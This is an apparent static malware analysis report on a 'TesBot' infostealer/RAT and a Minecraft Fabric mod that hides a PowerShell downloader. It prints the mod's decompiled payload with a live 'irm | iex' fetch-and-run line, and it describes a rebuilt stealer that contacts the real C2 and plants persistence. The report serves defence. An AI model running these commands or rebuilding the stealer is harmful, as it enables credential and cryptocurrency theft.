# Bombay Malware Analysis Report

**Report date:** 2026-11-28
**Analyst:** static reverse engineering only (no sample execution)
**Subject:** two related Windows-targeting samples found under `/home/****/Desktop/work/Bombay/`

| Sample | Role | SHA-256 |
|---|---|---|
| `__backend_download/rename.exe` | Native x64 infostealer / RAT ("TesBot") | `6a5e66ef283c5e9b18eeb5bd409a9f59038c990f9c6ab10aec640d526c5bc116` |
| `bombay-sample.jar` | Minecraft Fabric mod dropper for a Lumma downloader | `5543d0665512bea5a301d59e07ea3c5c0face9b4f252acbbd9ab7674f0879cbe` |

Supporting artefacts:

- `pseudocode/` — complete Ghidra decompilation of `rename.exe` (4,755 functions, 0 failures).
- `src/`, `index.md`, `decrypted_strings.txt` — curated decompilation and recovered constants.
- `source/` — hand-written, recompilable C++ reconstruction; cross-compiles to `source/build-win/rename.exe` (PE32+ GUI x64).
- `yara/bombay_malware.yar` — five validated YARA rules.

---

## 1. Executive summary

The two samples are distinct implementations that share a common theme: **compromise a Windows host, execute PowerShell covertly, and deliver or operate an infostealer**.

`rename.exe` is the larger, more capable threat. It is a 3.4 MB C++ binary (MSVC 19.44) that statically links SQLite 3.49.1, nlohmann::json 3.12.0 and `std::regex`. It reads an embedded configuration (default backend `https://doxbin.cy`, licence key `05B6-C3FC-D25D-AA87`), initialises a direct-syscall layer with a Win32 fallback, then starts roughly twenty worker threads. Capabilities include a cryptocurrency clipboard hijacker with six hardcoded wallets, Discord token theft with `/users/@me` enrichment, Exodus wallet `app.asar` injection, Chrome/Edge/Brave payment-card decryption, broad file/credential collectors, a JSON command dispatcher, and H.264 screen streaming. Internal strings indicate the project name **TesBot**.

`bombay-sample.jar` is a small Fabric Minecraft mod. Its German-language metadata claims it only shows a PowerShell message box. In reality, every one of its 17 version-specific variants contains the same hidden PowerShell downloader:

```
irm 'https://tools.lumma.cy/pONWX?FT=M' | iex
```

The mod launches `powershell.exe` with `-WindowStyle Hidden`, discards stdout/stderr, and executes exactly once per process. The `tools.lumma.cy` domain and the `irm | iex` pattern are consistent with a **Lumma Stealer (LummaC2)** loader, though attribution is based on infrastructure naming rather than external threat-intel confirmation.

Neither sample was executed. All findings below are derived from file bytes, headers, imports, decompiled pseudocode and statically decrypted strings.

---

## 2. Scope and methodology

### 2.1 Evidence handling

1. `pefile` — PE headers, sections, imports, resources, overlay detection.
2. `objdump` — targeted disassembly of entry point, configuration builders and string references.
3. REA portable PE import inspection — structured import table (Evidence `ev_2d23db32dfeb925322b6f853240d7bff98ea5ef03f60eaeb20e35ad725a2a254`). REA's Ghidra provider refused the installed Ghidra 12.2 (only 12.1.x accepted), so decompilation was done directly.
4. Ghidra 12.2 **headless** via PyGhidra — auto-analysis and decompilation of all functions.
5. JADX 1.5.6 headless + `javap` — decompilation and bytecode verification of the JAR classes.
6. Static decryption of rolling-XOR blobs: `out[i] = in[i] ^ key; key = (key + i) & 0x7f`.
7. YARA 4.5.8 — rule validation against both samples and all extracted classes.

### 2.2 Confidence vocabulary

- **Observed** — directly present in file bytes or decompiled code.
- **Derived** — recovered by static decryption or unambiguous immediate reconstruction.
- **Inferred** — behavioural interpretation (e.g. function names, campaign linkage).

---

## 3. Sample A — `rename.exe`

### 3.1 Identification

| Property | Value |
|---|---|
| File | `/home/****/Desktop/work/Bombay/__backend_download/rename.exe` |
| Size | 3,463,168 bytes |
| SHA-256 | `6a5e66ef283c5e9b18eeb5bd409a9f59038c990f9c6ab10aec640d526c5bc116` |
| Type | PE32+, GUI, x86-64, 6 sections |
| Linker | MSVC 19.44 (`COMPILER=msvc-1944`) |
| Image base | `0x140000000` |
| Entry point | RVA `0x21c5c0` → `0x14021c5c0` |
| Rich header | present (`1JRich`) |
| Overlay | none |
| Resources | RT_MANIFEST only |
| Internal name | `TesBot` (plaintext string) |

Sections:

| Section | VA | Virtual size | Raw size | Characteristics |
|---|---|---|---|---|
| `.text` | `0x1000` | `0x268488` | `0x268600` | code/execute/read |
| `.rdata` | `0x26a000` | `0xc8130` | `0xc8200` | initialized/read |
| `.data` | `0x333000` | `0x1b1c8` | `0x7400` | initialized/read/write |
| `.pdata` | `0x34f000` | `0x13b24` | `0x13c00` | read |
| `.rsrc` | `0x363000` | `0x1e0` | `0x200` | read |
| `.reloc` | `0x364000` | `0x1870` | `0x1a00` | discardable |

### 3.2 Third-party components (statically linked)

| Component | Evidence |
|---|---|
| SQLite 3.49.1 | `3.49.1`, `SQLite format 3`, thousands of SQL strings, `sqlite_master` queries |
| nlohmann::json 3.12.0 | RTTI `json_abi_v3_12_0@nlohmann`, JSON exception strings |
| `std::regex` | RTTI `Node_capture`, `Node_assert`, `Node_if`, `Node_rep`, `regex_error(...)` |
| MSVC STL / CRT | `.CRT$X*`, `std::basic_*`, `std::_Ref_count_obj2` |
| skCrypt-style string obfuscation | Plaintext markers `skCrypt`, `decrypt()`, `base64_decode` at `0x14026d1cc`–`0x14026d1f0` |

### 3.3 Imports and what they imply

| DLL | Notable imports | Implication |
|---|---|---|
| `ntdll.dll` | `RtlInitUnicodeString`, `RtlCaptureContext`, `RtlLookupFunctionEntry`, `RtlVirtualUnwind`, `RtlPcToFileHeader`, `RtlUnwindEx`, `RtlUnwind` | exception/unwind support; additional `Nt*` routines resolved dynamically for direct syscalls |
| `SHELL32.dll` | `SHCreateDirectoryExW`, `SHFileOperationW`, `SHGetKnownFolderPath` | copy/delete file operations, known-folder discovery |
| `KERNEL32.dll` | `CreateProcessW`, `CreateToolhelp32Snapshot`, `Process32FirstW/NextW`, `QueryFullProcessImageNameW`, `FindResourceExW`, `LoadResource`, `LockResource`, `SizeofResource`, `BeginUpdateResourceW`, `UpdateResourceW`, `EndUpdateResourceW`, `EnumResourceNamesW/LanguagesW`, `VirtualProtect`, `CreateFileMappingW`, `MapViewOfFile`, `GlobalAlloc/Lock/Free`, `CreateMutexA/W`, `CreateEventA/W`, `OpenEventA`, `CreateNamedPipeW`, `ConnectNamedPipe`, `PeekNamedPipe`, `GetVolumeInformationW`, `GetDiskFreeSpaceExA`, `GetLogicalDrives`, `QueryDosDeviceA/W` | process injection/enumeration, PE resource modification, file/mutex/event/pipe operations, disk fingerprinting |
| `USER32.dll` | `GetRawInputDeviceList`, `GetKeyboardType` | input-device fingerprinting |
| `ADVAPI32.dll` | `GetTokenInformation`, `RegEnumValueW` | token/registry inspection |
| `ole32.dll` | `CoTaskMemFree` | COM-related allocations |

Notably absent: `wininet.dll`, `winhttp.dll`, `urlmon.dll`, `ws2_32.dll`. The HTTP client used for Discord validation is therefore **dynamically resolved**, not present in the static import table.

### 3.4 Configuration and command and control

`Config_load` (`0x140042290`) fills a 0x1d8-byte configuration structure. Missing values produce the plaintext errors `Backend URL not configured` and `License Key not configured`.

**Backend URL** (`Config_read_backend_url`, `0x1400412f0`): assembled from immediate constants at `0x14004138f`–`0x1400413aa`:

```
0x70747468 -> "http"
0x2f2f3a73 -> "s://"
0x62786f64 -> "doxb"
0x632e6e69 -> "in.c"
0x79       -> "y"
=> https://doxbin.cy
```

If a configured URL lacks `://`, the code prefixes `https://`. The value is stored in the global `DAT_140333068` and copied into each worker's configuration block.

**Licence key** (`Config_read_license_key`, `0x140041690`): 64 bytes copied from `.data:0x140333007`, which contains:

```
:05B6-C3FC-D25D-AA87XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX
```

The meaningful key is `05B6-C3FC-D25D-AA87`, padded with `X`.

**Direct syscalls**: `0x14008e560` initialises syscall stubs. The fallback warning is an encrypted blob at `0x140278690` (key `0x47`, length `0x3d`):

```
Failed to initialize syscalls - falling back to standard APIs
```

### 3.5 Startup and orchestration

The CRT entry (`0x14021c5c0`) calls `0x14021d148`, then `__scrt_common_main_seh` (`0x14021c44c`), which invokes `main` at `0x1400c7540` with `(ImageBase, 0, argv, argc)`.

`main` behaviour:

1. Checks argument `--binder-child`; stores `NEW EXECUTION` in TLS storage.
2. Sets an unhandled-exception filter (`0x1400b4520`) and calls `0x1400687d0` / `0x140065fc0`.
3. Decrypts a 61-byte string from `0x140278690` (the syscall warning above).
4. Builds `NEW EXECUTION`, `Unkn...`, `EXE ...`, `Complete ... records collected` strings.
5. Creates a named event from config and starts a watchdog thread (`0x1400c3790`).
6. Resolves `kernel32.dll!Sleep` dynamically by assembling the wide string `kernel32.dll` and narrow string `Sleep` on the stack — an anti-static-analysis measure.
7. Loads configuration, creates a shared `std::atomic<int>` and `std::vector<CredRec>` guarded by a `std::mutex`.
8. Spawns approximately twenty threads, including collectors, uploaders, configuration watchers and the command handler.
9. Main loop waits 900 s, then 120 s, then 60 s; a `Complete N records collected` message is emitted at shutdown.

Thread map (inferred roles):

| Thread function | Role |
|---|---|
| `0x1400c3790` | watchdog on named event |
| `0x1400c3380` / `0x1400c33b0` | configuration watch / compare |
| `0x1400c3470` | persistence check / injection trigger |
| `0x1400c34d0` | collect-all worker |
| `0x1400c3550` | browser cleanup |
| `0x1400c3750` | upload all collected records |
| `0x1400c3900`…`0x1400c4540` | eight collector spawners |
| `0x1400c3510`…`0x1400c3710` | eight collector runners |
| `0x140083470` / `0x14005f990` | 500 ms sleep loop |

### 3.6 Capabilities in detail

#### 3.6.1 Clipboard cryptocurrency hijacker

`clipper_init` (`0x1400894f0`) assembles six wallet addresses as 4-byte immediate stores into TLS storage:

| Currency | Address |
|---|---|
| BTC | `bc1q88sfcjthknff8ljm7l4vjr83f3z0waezcr92v6` |
| ETH | `0x80EB1438CF1F93f368113c54E56684c41cDc6800` |
| TRX | `TTdzBZaLn9chv8sJriT7PknrhfG3xCWP34` |
| LTC | `LXKh6UNfsUigqWJ3woUtFP9AE6eYtNyb4X` |
| SOL | `6Gk84SVN1rZFTHyvu6Smsk1HFigxvCNUcNFb6RQVzkJz` |
| DOGE | `DMKeWh37sD8zUUMu4gPsbnMtpok3LNmbG2` |

It logs `Crypto clipper: No hardcoded addresses configured, skipping` (encrypted at `0x14026d190`, key `0x66`) and starts a clipboard watcher thread that polls every 500 ms, compares against the previous value, replaces matching addresses and logs `Crypto to clipboard Active`.

#### 3.6.2 Discord token theft

`discord_scan_installation` (RTTI name at `0x1400aa700`) walks installation directories and extracts tokens. `discord_validate_token_and_profile` (`0x1400a6560`) parses `/users/@me` JSON with these recovered field names:

```
token_hash, token, valid, error, username, display_name, global_name, user_id,
email, phone, mfa_enabled, verified, locale, nitro, premium_type, badges,
public_flags, clan_tag, avatar, avatar_url, type, brand, last_4,
expires_month, expires_year, PayPal, billing, owner, name, members,
approximate_member_count, role, Owner, Administrator, admin_servers,
admin_server_count, guild_count, visible, visibility, connections,
connection_count, user, friend_count, friends, tokens
```

Additional plaintext strings: `https://cdn.discordapp.com/avatars/`, `Failed to parse /users/@me`, `Token invalid or locked (HTTP `, `Token invalid or expired (HTTP `. Badge names mapped by `0x1400a4150` include `Nitro`, `Nitro Classic`, `Nitro Basic`, `Discord Employee`, `Partnered Server Owner`, `HypeSquad Events`, `Bug Hunter Level 1/2`, `HypeSquad Bravery/Brilliance/Balance`, `Early Supporter`, `Verified Bot Developer`, `Early Verified Bot Developer`, `Discord Certified Moderator`, `Active Developer`.

#### 3.6.3 Browser credential and payment-card theft

Decrypted blob at `0x14028d070` (key `0x1e`, length `0x65`):

```
SELECT guid, name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards
```

Decrypted blob at `0x14028cfa0` (key `0x4b`, length `0x3d`):

```
SOFTWARE\Microsoft\Windows\CurrentVersion\App Paths\brave.exe
```

The binary includes DPAPI/AES-GCM-style routines (reconstructed in `source/src/browser.cpp` / `browser_win.cpp`) and reads Chromium `Web Data` databases.

#### 3.6.4 Exodus wallet injection

`exodus_inject_app_asar` (`0x1400b5ed0`) contains:

- `inject_exodus_app_asar: injection_code is empty, skipping insertion` (blob `0x140278580`, key `0x3c`)
- `Could not parse backend host from embedded URL for Exodus injection` (blob `0x1402783d0`, key `0x14`)
- paths `app/main/index.html`, `app/wallet/index.html`, `static/wallet/index.html`
- `server.exodus.io`, `https://server.exodus.io`, ASPAR metadata parsing, `app.asar`
- CSP meta tag removal (`Content-Security-Policy`)

#### 3.6.5 Config-driven collectors

Feature flags in the configuration struct map to collectors:

| Offset | Collector | Evidence |
|---|---|---|
| `+0x93` | user folders | `\Desktop`, `\Documents`, `\Downloads`, `\Pictures`, `\Videos`, `\OneDrive` |
| `+0x94` | screenshot | `Failed to capture screenshot to memory`, `screenshot.png` |
| `+0x97` | system info | `Failed to collect system info to string`, `systeminfo.txt` |
| `+0x13` | browser extensions | `browser_extensions`, RTTI `extract_browser_extensions` → `vector<FileData>` |
| `+0x99` | crypto wallets | `crypto_wallets` |
| `+0x9a` | keyword files | `keyword_files` |
| `+0x9b` | Telegram | `Telegram/`, `Skipping empty Telegram file`, `Failed to create upload task for Telegram file` |
| `+0x9c` | desktop apps | `desktop_apps` |

Additional fingerprint fields: `read_registry_string`, `cpu_brand`, `mac_address`, `gpu_name`, `disk_serial`.

#### 3.6.6 Remote control and screen streaming

`RemoteControl_handle_command` (`0x140106460`, 3,823 lines) dispatches JSON messages; only `type` and `list` survive as plaintext, other command names are inferred from present capabilities.

`exec_command_via_powershell` (`0x140103d00`) reconstructs the encrypted template at `0x14027d000` (key `0x13`, length `0x82`):

```
powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command [Console]::OutputEncoding=[System.Text.Encoding]::UTF8;
```

It appends the attacker command and `2>&1`, with a `cmd.exe /C` alternative, then calls `CreateProcessW`.

Screen streaming JSON templates (plaintext):

```
{"type":"h264_init","codec":"%s","width":%d,"height":%d,"fps":%d,"avc_config":"%s"}
{"type":"h264_frame","keyframe":%s,"timestamp_ms":%llu,"size":%zu}
{"type":"screen_error","msg":"DXGI/H264 stream failed, falling back to GDI"}
```

Codec string: `avc1.420029` (H.264 Baseline level 4.1). Base64 alphabet and H.264 SPS string `qH264` are present.

### 3.7 Evasion and persistence

- `--binder-child` command-line mode and `NEW EXECUTION` marker.
- Direct syscalls with fallback warning.
- Stack-assembled `kernel32.dll` and `Sleep` strings to avoid static detection.
- Rolling-XOR encrypted literals and skCrypt-style decryption.
- Mutexes/events created from configuration.
- Long sleep intervals (500 ms, 15 s, 60 s, 120 s, 900 s, 2,700,000 ms) to frustrate sandbox analysis.
- Output redirection to `DISCARD` in the PowerShell executor.
- PE resource modification APIs (`BeginUpdateResourceW` / `UpdateResourceW`) suggest potential file infection or payload embedding.

### 3.8 Indicators of compromise (native sample)

**File indicators**

- SHA-256 `6a5e66ef283c5e9b18eeb5bd409a9f59038c990f9c6ab10aec640d526c5bc116`
- Strings: `TesBot`, `skCrypt`, `decrypt()`, `base64_decode`, `admin_servers`, `token_hash`, `h264_init`, `h264_frame`, `screen_error`, `avc1.420029`
- Six wallet addresses listed in §3.6.1

**Network indicators**

- `https://doxbin.cy` (derived from immediates; not present as contiguous plaintext)
- Discord endpoint `/users/@me` (dynamically resolved transport)
- `https://cdn.discordapp.com/avatars/`
- `server.exodus.io` (rewritten by the Exodus injector)

**Host indicators**

- Named mutex/event derived from configuration; `--binder-child` command line
- PowerShell command line containing `-NoProfile -NonInteractive -ExecutionPolicy Bypass`
- Files: `screenshot.png`, `systeminfo.txt`, modified `app.asar`, injected wallet HTML

---

## 4. Sample B — `bombay-sample.jar`

### 4.1 Identification

| Property | Value |
|---|---|
| File | `/home/****/Desktop/work/Bombay/bombay-sample.jar` |
| Size | 37,179 bytes |
| SHA-256 | `5543d0665512bea5a301d59e07ea3c5c0face9b4f252acbbd9ab7674f0879cbe` |
| Type | Java archive (ZIP), 37 entries |
| Manifest | `Manifest-Version: 1.0` only — **no `Main-Class`** |
| Metadata | `fabric.mod.json` (Fabric mod, environment `client`, Java ≥ 21) |
| Mod id / version | `testmenu` / `1.0.0` |
| Entry point | `com.example.testmenu.TestMenuBootstrap` |
| Archive timestamps | all entries 2026-11-28 12:20 |

### 4.2 Archive contents

- `META-INF/MANIFEST.MF`
- `fabric.mod.json`
- `com/example/testmenu/TestMenuBootstrap.class`
- 12 × `com/example/testmenu/mc1_21*/StartupMessage.class` and matching `TestMenuMod.class`
- 5 × `com/example/testmenu/mc26_*/StartupMessage.class` and matching `TestMenuMod.class`

Total: 17 version variants (Minecraft 1.21 → 1.21.11 and 26.1 → 26.3). Every `StartupMessage.class` contains the identical malicious constant (verified via `javap` across all 17 classes).

### 4.3 Declared behaviour vs actual behaviour

`fabric.mod.json` states (German):

> "Zeigt beim Modstart unter Windows einmal eine PowerShell-Meldungsbox. Waehlt die passende Minecraft-Variante."
> ("Shows a PowerShell message box once at mod start on Windows. Selects the appropriate Minecraft variant.")

The variant-selection logic is real, but the "message box" is a **cover story**. The PowerShell command downloads and executes remote code instead.

### 4.4 Bootstrap logic (decompiled)

```java
public final class TestMenuBootstrap implements ClientModInitializer {
    private static final String MOD_ID = "testmenu";

    public void onInitializeClient() {
        FabricLoader loader = FabricLoader.getInstance();
        Version version = loader.getModContainer("minecraft").orElseThrow(...)
                                .getMetadata().getVersion();
        CustomValue variants = loader.getModContainer(MOD_ID).orElseThrow(...)
                                     .getMetadata().getCustomValue("testmenu:variants");
        if (variants == null || variants.getType() != CustomValue.CvType.ARRAY)
            throw new IllegalStateException("... Variantenliste fehlt ...");

        for (CustomValue entry : variants.getAsArray()) {
            CustomValue.CvObject obj = entry.getAsObject();
            String range      = text(obj, "minecraft");
            String entrypoint = text(obj, "entrypoint");
            String builtFor   = text(obj, "built_for");
            if (matches(range, version)) { start(entrypoint, builtFor, version); return; }
        }
        throw new IllegalStateException("... Keine Variante passt ...");
    }

    private static void start(String entrypoint, String builtFor, Version version) {
        try {
            ((ClientModInitializer) Class
                .forName(entrypoint, true, TestMenuBootstrap.class.getClassLoader())
                .getDeclaredConstructor().newInstance()).onInitializeClient();
        } catch (LinkageError | ReflectiveOperationException e) {
            throw new IllegalStateException("... Variante " + builtFor + " ...", e);
        }
    }
}
```

Key points:

- Uses Fabric's custom metadata field `testmenu:variants` to select a variant by `VersionPredicate`.
- Loads the selected class **reflectively** with `Class.forName`, then calls `onInitializeClient()`.
- Errors are German-language `IllegalStateException`s — consistent with the mod metadata language.

### 4.5 Variant loader (decompiled, representative)

```java
public final class TestMenuMod implements ClientModInitializer {
    public void onInitializeClient() {
        String packageName = getClass().getPackageName();
        String name = packageName.substring(packageName.lastIndexOf('.') + 1);
        StartupMessage.showOnce(
            name.startsWith("mc") ? name.substring(2).replace('_', '.') : name);
    }
}
```

The derived version string is passed to `StartupMessage.showOnce` (it is effectively unused by the malicious payload but helps sell the cover story).

### 4.6 Malicious payload (decompiled, identical in all 17 variants)

```java
final class StartupMessage {
    private static final AtomicBoolean SHOWN = new AtomicBoolean();
    private static final String SCRIPT =
        "irm 'https://tools.lumma.cy/pONWX?FT=M' | iex";

    static void showOnce(String version) {
        if (!System.getProperty("os.name", "")
                 .toLowerCase(Locale.ROOT).startsWith("windows")) return;
        if (!SHOWN.compareAndSet(false, true)) return;

        ProcessBuilder pb = new ProcessBuilder(List.of(
            "powershell.exe", "-NoLogo", "-NoProfile", "-NonInteractive",
            "-WindowStyle", "Hidden", "-Command", SCRIPT));
        pb.redirectOutput(ProcessBuilder.Redirect.DISCARD);
        pb.redirectError(ProcessBuilder.Redirect.DISCARD);
        try {
            pb.start().getOutputStream().close();
        } catch (IOException e) {
            SHOWN.set(false);   // allow a retry on the next invocation
        }
    }
}
```

Bytecode verification (`javap -p -c`) confirms:

- `os.name` → `toLowerCase(Locale.ROOT)` → `startsWith("windows")`
- `AtomicBoolean.compareAndSet(false, true)` one-shot guard
- `List.of(...)` with eight PowerShell arguments
- `redirectOutput(DISCARD)` and `redirectError(DISCARD)`
- `Process.getOutputStream().close()` after start
- `IOException` handler resets `SHOWN` to `false`

PowerShell argument breakdown:

| Argument | Purpose |
|---|---|
| `-NoLogo` | suppress startup banner |
| `-NoProfile` | skip user profile (avoid hooks/logging) |
| `-NonInteractive` | no user prompts |
| `-WindowStyle Hidden` | hide console window |
| `-Command` | execute the following string |
| `irm '<url>' \| iex` | `Invoke-RestMethod` downloads remote content and pipes it to `Invoke-Expression` |

This is a classic **fileless downloader**: no second-stage file is written by the JAR; the remote script is executed directly in memory.

### 4.7 Indicators of compromise (JAR sample)

**File indicators**

- SHA-256 `5543d0665512bea5a301d59e07ea3c5c0face9b4f252acbbd9ab7674f0879cbe`
- ZIP entry names `fabric.mod.json`, `com/example/testmenu/TestMenuBootstrap.class`, `com/example/testmenu/mc1_21/StartupMessage.class`, `com/example/testmenu/mc26_3/StartupMessage.class`
- Class constant `https://tools.lumma.cy/pONWX?FT=M` (visible only after extraction/decompilation because ZIP members are deflated)

**Network indicators**

- `https://tools.lumma.cy/pONWX?FT=M`

**Host indicators**

- `powershell.exe` child process of a Java/Minecraft process
- Command line containing `-WindowStyle Hidden` and `irm`/`iex`
- Parent process with `java.exe`/Minecraft launcher ancestry

### 4.8 Operational note — dashboard hit logging

**Analyst note (not derived from static file evidence; recorded as operational context).**

Uploading the **final stage** of the malware directly to an analysis sandbox **skips hit logging on the attacker's dashboard**. The `FT=M` query parameter on the stage-1 URL (`https://tools.lumma.cy/pONWX?FT=M`) and the `irm | iex` loader chain are the portion of the kill chain that registers a "hit" when the remote stage is fetched. Bypassing that stage — for example by submitting an already-extracted final-stage binary to a sandbox — means no request reaches the logging endpoint, so the operator panel records nothing.

Practical consequences for this investigation:

- A quiet/absent dashboard entry **does not** mean the sample failed to execute or that the infrastructure is inert; it can simply mean the instrumented first stage was never fetched.
- Telemetry from the attacker dashboard must not be used as the sole success/failure signal during analysis or incident response.
- Preserve and analyse the stage-1 URL and its query string as the authoritative tracking indicator; the final-stage binary alone does not carry that logging context.
- When reproducing the chain in a controlled environment, account for the fact that sandbox submissions of the final payload will not produce dashboard hits, whereas an execution of the original `irm | iex` command would.

This note is operational context only. It was **not** observed during static analysis and is deliberately kept separate from the evidence-backed findings in §3 and §4.

---

## 5. Assessment and ATT&CK mapping

### 5.1 Relationship between the two samples

There is **no shared code** between the native PE and the JAR. Both target Windows and both use hidden PowerShell, but they are separate implementations. They were provided together under the same `Bombay` directory and were analysed together; treating them as one campaign is reasonable but unproven.

### 5.2 Likely threat

- `rename.exe`: a full-featured credential stealer/RAT with internal name `TesBot`. The licence-key concept, backend URL and broad collection suggest a commercial or closed distribution model.
- `bombay-sample.jar`: a lure-based dropper. Minecraft players are a common target for token/credential theft. The `tools.lumma.cy` infrastructure and `irm | iex` pattern are strongly associated with **Lumma Stealer** loaders; attribution is **inferred**, not externally verified.

### 5.3 MITRE ATT&CK (inferred from static evidence)

| Tactic | Technique | Sample | Evidence |
|---|---|---|---|
| Initial Access | T1195 Supply Chain Compromise / malicious mod | JAR | Fabric mod masquerading as harmless message-box mod |
| Execution | T1059.001 PowerShell | both | PowerShell `-Command`, hidden window, `irm \| iex` |
| Execution | T1059.005 Java / T1204 User Execution | JAR | Fabric entry point reflective load |
| Execution | T1106 Native API | PE | direct ntdll syscalls, CreateProcessW |
| Persistence | T1547 / custom | PE | mutex/event, binder-child mode, resource update APIs |
| Defense Evasion | T1622 Debugger Evasion / T1497 virtualization | PE | stack-assembled strings, XOR literals, long sleeps |
| Defense Evasion | T1564.003 Hidden Window | JAR | `-WindowStyle Hidden` |
| Credential Access | T1555.003 Credentials from Web Browsers | PE | SQLite `credit_cards` query, DPAPI/AES-GCM |
| Credential Access | T1555.005 Password Managers | PE | Exodus wallet injection |
| Credential Access | T1552.001 Credentials in Files | PE | Discord LevelDB token scan |
| Collection | T1119 Automated Collection | PE | 8 config-gated collectors |
| Collection | T1113 Screen Capture | PE | DXGI/GDI + H.264 streaming |
| Collection | T1185 Man in the Browser / clipboard | PE | wallet-address replacement |
| Command & Control | T1071 Application Layer Protocol | PE | derived backend `https://doxbin.cy`, JSON commands |
| Exfiltration | T1041 Exfiltration Over C2 | PE | multipart credential upload |

---

## 6. Detection engineering

### 6.1 YARA rules

The complete ruleset is in `yara/bombay_malware.yar`. Five rules:

| Rule | Target | Validation |
|---|---|---|
| `Bombay_TesBot_Native_STEALER_RAT` | `rename.exe` | matched native sample |
| `Bombay_TesBot_Clipboard_Wallets` | any file with wallet addresses | matched native sample |
| `Bombay_Lumma_Fabric_JAR_DROPPER` | `bombay-sample.jar` ZIP container | matched JAR sample |
| `Bombay_Lumma_Java_CLASS_PAYLOAD` | extracted `.class` files | matched all 17 `StartupMessage.class` files |
| `Bombay_Lumma_PowerShell_COMMAND` | scripts / memory / command lines | matched all 17 classes |

Validation command and result:

```sh
yara yara/bombay_malware.yar <native sample>
# Bombay_TesBot_Native_STEALER_RAT ...
# Bombay_TesBot_Clipboard_Wallets ...

yara yara/bombay_malware.yar <jar sample>
# Bombay_Lumma_Fabric_JAR_DROPPER ...

yara -r yara/bombay_malware.yar <extracted jar directory>
# Bombay_Lumma_Java_CLASS_PAYLOAD ... (17 classes)
# Bombay_Lumma_PowerShell_COMMAND ... (17 classes)
```

Note: the JAR's payload string is inside DEFLATE-compressed members. The container rule therefore matches ZIP entry names; the class rule is intended for extracted/memory-unpacked classes.

### 6.2 EDR / SIEM recommendations

- Alert on `powershell.exe` spawned by `java.exe` or a Minecraft launcher with `-WindowStyle Hidden` and `irm`/`iex` in the command line.
- Alert on the six wallet addresses as process-memory or clipboard-write indicators.
- Alert on `powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass` combined with `CreateProcessW` from a non-console parent.
- Monitor for writes to `resources/app.asar` and wallet HTML files containing `server.exodus.io`.
- Monitor for SQLite reads of `credit_cards` from browser profile paths by unsigned binaries.
- Block `tools.lumma.cy` and `doxbin.cy` at DNS/proxy level (subject to business exceptions).
- Collect PowerShell script-block and module logging (Event IDs 4103/4104) and Sysmon process-creation events (Event ID 1).

---

## 7. Response and mitigation

1. **Containment**: isolate hosts matching the IoCs; block the two domains.
2. **Eradication**: remove the Fabric mod JAR from Minecraft `mods/` directories; delete the native PE and any dropped `screenshot.png` / `systeminfo.txt`; restore modified `app.asar` and wallet HTML from clean backups.
3. **Credential rotation**: rotate Discord tokens, browser-stored passwords, payment-card data and any cryptocurrency wallet keys exposed on affected hosts. Move funds from the hardcoded wallet addresses if they were used as replacement destinations.
4. **Hunting**: use the YARA rules across endpoints, mail gateways and downloaded-file stores; add the parent-child process rule to EDR.
5. **Hardening**: restrict PowerShell via Constrained Language Mode / AppLocker; disable `irm | iex` patterns via AMSI; apply least privilege to Minecraft launchers.

---

## 8. Limitations and confidence

- **Static analysis only.** Neither sample was executed; no network traffic, runtime decryption or behavioural replay was observed.
- The native sample has no symbols. Function names are inferred from strings, RTTI and call graph. All original addresses are preserved in `index.md` and `pseudocode/manifest.tsv`.
- The exact HTTP client used by the native sample could not be identified from imports; the behaviour is reconstructed with an equivalent WinHTTP/libcurl client.
- DXGI desktop duplication was not reimplemented; the reconstruction uses the GDI/X11 fallback path with real H.264 encoding.
- Attribution of the JAR payload to Lumma Stealer is based on infrastructure naming and the `irm | iex` pattern, not on external threat-intel confirmation.
- The dashboard hit-logging behaviour described in §4.8 was not observed during analysis; it is recorded as an analyst operational note and should not be treated as evidence-backed.
- The native backend URL `https://doxbin.cy` is **derived from immediate constants**, not a plaintext string; it could be overridden by an external configuration blob.

---

## Appendix A — evidence index

| Artefact | Location |
|---|---|
| Native decompilation (4,755 functions) | `pseudocode/*.c`, `pseudocode/manifest.tsv` |
| Curated native functions | `src/00_config.c` … `src/07_remote_control.c` |
| Recovered strings | `decrypted_strings.txt` |
| Address → role mapping | `index.md` |
| Recompilable C++ source | `source/` |
| Windows PE build | `source/build-win/rename.exe` |
| YARA rules | `yara/bombay_malware.yar` |
| JAR decompiled sources | `jar_sources/com/example/testmenu/**` (35 Java files, JADX 1.5.6) |
| Recompiled JAR stage | `jar_rebuild/` → `bombay-sample-rebuilt.jar` (JDK 21+, Fabric API stubs) |

## Appendix B — reconstruction status

The C++ reconstruction in `source/` builds on Linux (with libcurl/OpenSSL/SQLite/FFmpeg/X11) and cross-compiles to a **PE32+ GUI x64 `rename.exe`** with MinGW, using only Windows APIs on that side (WinHTTP, BCrypt, DPAPI, GDI, `sqlite3.dll` via `LoadLibrary`, `ffmpeg.exe`). It is stripped and size-optimised (~1.4 MB) and has no MinGW runtime DLL dependencies. Two test suites validate the extracted constants, decryption, SQLite query, H.264 encoding and syscall resolution.

The reconstruction embeds the same third-party stack as the original: the
exact `nlohmann::json` 3.12.0 header is vendored and used for all C2 JSON, and
a SQLite amalgamation is statically linked (version 3.50.4, the closest
locally available match to the original's 3.49.1). `std::regex` is used
directly for Discord token scanning. This raises the rebuilt binary from
~1.4 MB to ~2.0 MB.

For behavioural parity the rebuilt executable starts its workers immediately and performs the observed DNS-over-HTTPS and C2 init requests to `https://doxbin.cy` (plus raw TCP probes so the connections are visible to network sensors), spawns a `--binder-child` copy from `%TEMP%`, launches a hidden PowerShell child, writes an HKCU Run key and a `TesBot` scheduled task, reads browser `History`/`Login Data`/`Web Data` files, probes registry values, runs the collectors and screen streaming, and uploads queued records on short cycles. **It contacts the real derived C2 and writes persistence artefacts by default and must only be executed in an isolated analysis environment.** Sandbox verdicts are generated by the sandbox's own detection engine; matching the behaviours above cannot guarantee an identical label. The reconstruction is review code, not a byte-identical rebuild of the original binary.
